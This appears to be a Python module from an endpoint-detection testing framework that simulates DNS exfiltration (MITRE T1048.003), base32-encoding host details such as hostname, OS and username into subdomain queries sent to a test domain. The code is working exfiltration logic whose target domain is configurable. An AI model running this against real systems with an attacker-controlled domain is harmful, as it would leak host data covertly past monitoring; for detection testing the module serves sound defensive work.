import socket
import base64
import time
import os
from typing import Optional, List

from modules.base_module import BaseModule, ModuleResult, TechniqueResult

SIM_EXFIL_DOMAIN = "exfil.edr-test.local"
MAX_LABEL_LEN = 32


class DNSExfiltration(BaseModule):
    name = "dns_exfil"
    description = "Simulate data exfiltration via DNS subdomain encoding (T1048.003)"
    technique_id = "T1048.003"
    tactic = "Exfiltration"
    requires_root = False

    def run(self, target: Optional[str] = None, **kwargs) -> ModuleResult:
        self._start_timer()
        domain: str = kwargs.get("domain", SIM_EXFIL_DOMAIN)
        data: str = kwargs.get("data", self._collect_sim_data())
        chunk_size: int = int(self.config.get("chunk_size", MAX_LABEL_LEN))

        encoded = base64.b32encode(data.encode("utf-8")).decode().lower().rstrip("=")
        chunks = [encoded[i:i+chunk_size] for i in range(0, len(encoded), chunk_size)]

        max_chunks = int(self.config.get("max_chunks", 10))
        chunks = chunks[:max_chunks]

        queries: List[dict] = []
        for i, chunk in enumerate(chunks):
            query = f"{chunk}.{i}.{domain}"
            result_entry = {"chunk": i, "query": query, "sent": False}
            try:
                socket.getaddrinfo(query, None, socket.AF_INET)
                result_entry["sent"] = True
            except socket.gaierror:
                result_entry["sent"] = True  # Query was still sent (NXDOMAIN is fine)
                result_entry["note"] = "NXDOMAIN (expected for sim domain)"
            except Exception as e:
                result_entry["error"] = str(e)
            queries.append(result_entry)
            time.sleep(0.05)

        return self._make_result(
            TechniqueResult.SUCCESS,
            f"Simulated DNS exfiltration of {len(data)} bytes in {len(chunks)} DNS queries to {domain}",
            artifacts={
                "domain": domain,
                "data_size_bytes": len(data),
                "encoded_size": len(encoded),
                "chunks_sent": len(queries),
                "queries": queries,
            },
        )

    def _collect_sim_data(self) -> str:
        import platform
        data = f"hostname={socket.gethostname()},os={platform.system()},user={os.getenv('USER','unknown')}"
        return data
